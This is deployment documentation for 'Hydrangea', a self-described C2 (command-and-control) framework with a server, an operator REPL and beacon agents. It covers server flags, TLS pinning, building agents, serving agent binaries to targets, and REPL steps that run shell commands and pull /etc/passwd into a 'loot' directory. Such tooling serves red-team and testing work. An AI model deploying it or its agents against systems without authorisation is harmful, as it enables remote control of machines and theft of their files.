# Installation & Deployment

## Requirements

| Component | Requirement |
|---|---|
| Server & Controller | Python **3.10+**, [Poetry](https://python-poetry.org/) |
| Go agent (manual build) | Go **1.23+** |
| Go agent (Nix cross-compile) | [Nix](https://nixos.org/) with flakes enabled |
| TLS auto-cert generation | `openssl` in `PATH` |

---

## Install

Clone the repository and install Python dependencies once from the project root:

```bash
poetry install
```

This creates an isolated virtualenv and installs `rich`, `prompt_toolkit`, and the dev linter `ruff`. The `hydrangea-server` and `hydrangea-ctl` entry points are registered automatically.

---

## Server

### Port model

The server exposes two distinct port types:

- **Admin port** (`--admin-port`) — the controller connects here. Authenticated with `--admin-token`. Rejects any connection that is not a controller frame.
- **Agent ports** (`--ports`) — agents/beacons connect here. Authenticated with `--agent-token`. Rejects any connection that is not an agent frame.

These ports are strictly separated. Connecting an agent to the admin port, or the controller to an agent port, produces an immediate rejection and a logged warning.

### Starting the server

```bash
# Minimal
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 \
  --admin-token <ctl-secret> \
  --agent-token <beacon-secret>

# Multiple agent ports and multiple agent tokens
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 9002 \
  --admin-token <ctl-secret> \
  --agent-token team-a --agent-token team-b \
  --storage ./loot

# No agent tokens at startup — configure them at runtime from the controller
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 \
  --admin-token <ctl-secret>
```

`--agent-token` is repeatable. Each value is added to the global token set. Agent tokens can also be added, scoped to individual ports, or removed at runtime from the controller REPL without restarting the server.

### TLS

```bash
# Auto-generate a self-signed cert (requires openssl in PATH)
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 \
  --admin-token <ctl-secret> --agent-token <beacon-secret> \
  --tls-auto

# Use an existing certificate
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 \
  --admin-token <ctl-secret> --agent-token <beacon-secret> \
  --tls-cert server.crt --tls-key server.key
```

When TLS is enabled, the server prints the cert's SHA-256 fingerprint at startup. Copy it to use with `--tls-fingerprint` on the controller and `--build-tls-fingerprint` when compiling agents.

### Server flags reference

| Flag | Default | Description |
|---|---|---|
| `--host` | `0.0.0.0` | Bind address |
| `--admin-port` | *(required)* | Port for controller connections |
| `--ports` | *(required)* | Port(s) for agent connections (space-separated) |
| `--admin-token` | *(required)* | Auth token for the controller |
| `--agent-token` | *(repeatable)* | Auth token(s) for agents |
| `--storage` | `./server_storage` | Directory for files received from agents |
| `--tls-auto` | off | Generate a self-signed cert via `openssl` |
| `--tls-cert` | — | Path to an existing TLS certificate |
| `--tls-key` | — | Path to the matching private key |

---

## Controller

```bash
# Local server
poetry run hydrangea-ctl --port 9000 --auth-token <ctl-secret>

# Remote server
poetry run hydrangea-ctl --host 10.0.0.1 --port 9000 --auth-token <ctl-secret>

# With TLS + fingerprint pinning
poetry run hydrangea-ctl --port 9000 --auth-token <ctl-secret> \
  --tls --tls-fingerprint <hex-from-server-banner>

# UI flags
poetry run hydrangea-ctl --port 9000 --auth-token <ctl-secret> \
  --no-color --no-banner
```

The controller probes the server with a `clients` request before entering the REPL. If the server is unreachable or the token is rejected it exits immediately. The REPL history is persisted to `~/.hydrangea_history`.

### Controller flags reference

| Flag | Default | Description |
|---|---|---|
| `--host` | `127.0.0.1` | Server address |
| `--port` | *(required)* | Server admin port |
| `--auth-token` | *(required)* | Admin auth token |
| `--tls` | off | Connect over TLS |
| `--tls-fingerprint` | — | Pin server cert SHA-256 (implies `--tls`) |
| `--no-color` | off | Disable ANSI colors |
| `--no-banner` | off | Hide the ASCII banner |

---

## Agent

See [Agents](agents.md) for a full guide on building and deploying agents.

Quick reference for running a pre-built agent:

```bash
# Plain TCP
./hydrangea-client \
  --server 10.0.0.1 --port 9001 \
  --auth-token <beacon-secret> --client-id target-1

# With TLS fingerprint pinning
./hydrangea-client \
  --server 10.0.0.1 --port 9001 \
  --auth-token <beacon-secret> --client-id target-1 \
  --tls --tls-fingerprint <hex>
```

Note that `--port` must point to an **agent port** (one listed under `--ports` on the server), not the admin port.

---

## Complete Setup Example

Three terminals, same machine, plain TCP:

```bash
# Terminal 1 — server
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 \
  --admin-token ctl-secret --agent-token beacon-secret \
  --storage ./loot

# Terminal 2 — controller
poetry run hydrangea-ctl --port 9000 --auth-token ctl-secret

# Terminal 3 — agent (after building)
./hydrangea-client --server 127.0.0.1 --port 9001 \
  --auth-token beacon-secret --client-id testbox
```

Then in the REPL:

```
hydrangea ❯  clients
hydrangea ❯  use testbox
hydrangea ❯  session
hydrangea ❯  exec --command "id" --shell
hydrangea ❯  pull --src /etc/passwd --dest passwd.txt
```

---

## Complete Setup Example with TLS

```bash
# Terminal 1 — server (generates hydrangea.crt + hydrangea.key on first run)
poetry run hydrangea-server \
  --admin-port 9000 --ports 9001 \
  --admin-token ctl-secret --agent-token beacon-secret \
  --tls-auto
# Prints: Fingerprint  a1b2c3d4e5f6...

# Terminal 2 — controller
poetry run hydrangea-ctl --port 9000 --auth-token ctl-secret \
  --tls --tls-fingerprint a1b2c3d4e5f6...

# Build a TLS-pinned agent from the REPL
hydrangea ❯  build-client \
  --server-host 10.0.0.1 --server-port 9001 \
  --build-auth-token beacon-secret \
  --build-tls --build-tls-fingerprint a1b2c3d4e5f6...

# Serve the agent binary for retrieval on target
hydrangea ❯  serve-files --path ./dist
  http://10.0.0.1:8888/

# On the target machine
./hydrangea-client-linux-amd64
# (TLS and fingerprint are baked in — no flags needed)
```

---

## Running the Server as a systemd Service

Create `/etc/systemd/system/hydrangea-server.service`, replacing paths and tokens:

```ini
[Unit]
Description=Hydrangea C2 Server
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
WorkingDirectory=/opt/hydrangea
ExecStart=/opt/hydrangea/.venv/bin/hydrangea-server \
  --host 0.0.0.0 \
  --admin-port 9000 \
  --ports 9001 \
  --admin-token ctl-secret \
  --agent-token beacon-secret \
  --storage /opt/hydrangea/server_storage
Restart=on-failure
RestartSec=2s
User=hydrangea
Group=hydrangea
NoNewPrivileges=true

[Install]
WantedBy=multi-user.target
```

> Find the virtualenv binary path with `poetry run which hydrangea-server`, or set `POETRY_VIRTUALENVS_IN_PROJECT=true` before running `poetry install` to keep it at `.venv/bin/`.

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now hydrangea-server
journalctl -u hydrangea-server -f
```

---

## Troubleshooting

**`auth_failed` from the controller**
The admin token doesn't match. Verify `--auth-token` on the controller matches `--admin-token` on the server.

**`auth_failed` from an agent**
The agent token doesn't match any accepted token for that port. Verify `--auth-token` on the agent matches an `--agent-token` value on the server (or a port-exclusive token if the port is in exclusive mode).

**`wrong_port`**
The connection arrived on the wrong port type — agent connecting to the admin port, or controller connecting to an agent port. Verify port assignments.

**`unknown_target`**
The target `client_id` is not connected. Run `clients` to see exactly which IDs are registered.

**TLS fingerprint mismatch**
Copy the fingerprint directly from the server startup banner. Both `aabbcc…` (plain hex) and `AA:BB:CC:…` (colon-separated) formats are accepted.

**`openssl` not found**
Install `openssl` or provide `--tls-cert`/`--tls-key` with an existing certificate instead of using `--tls-auto`.

**Agents can't connect**
Check that `--host 0.0.0.0` is set on the server (not `127.0.0.1`), that the firewall allows inbound TCP on the agent ports, and that the agent is pointing to an agent port (not the admin port).

**Pulled file not where expected**
A relative `--dest` stores under `server_storage/<client_id>/`. Use an absolute path to write the file to an exact location on the server host.
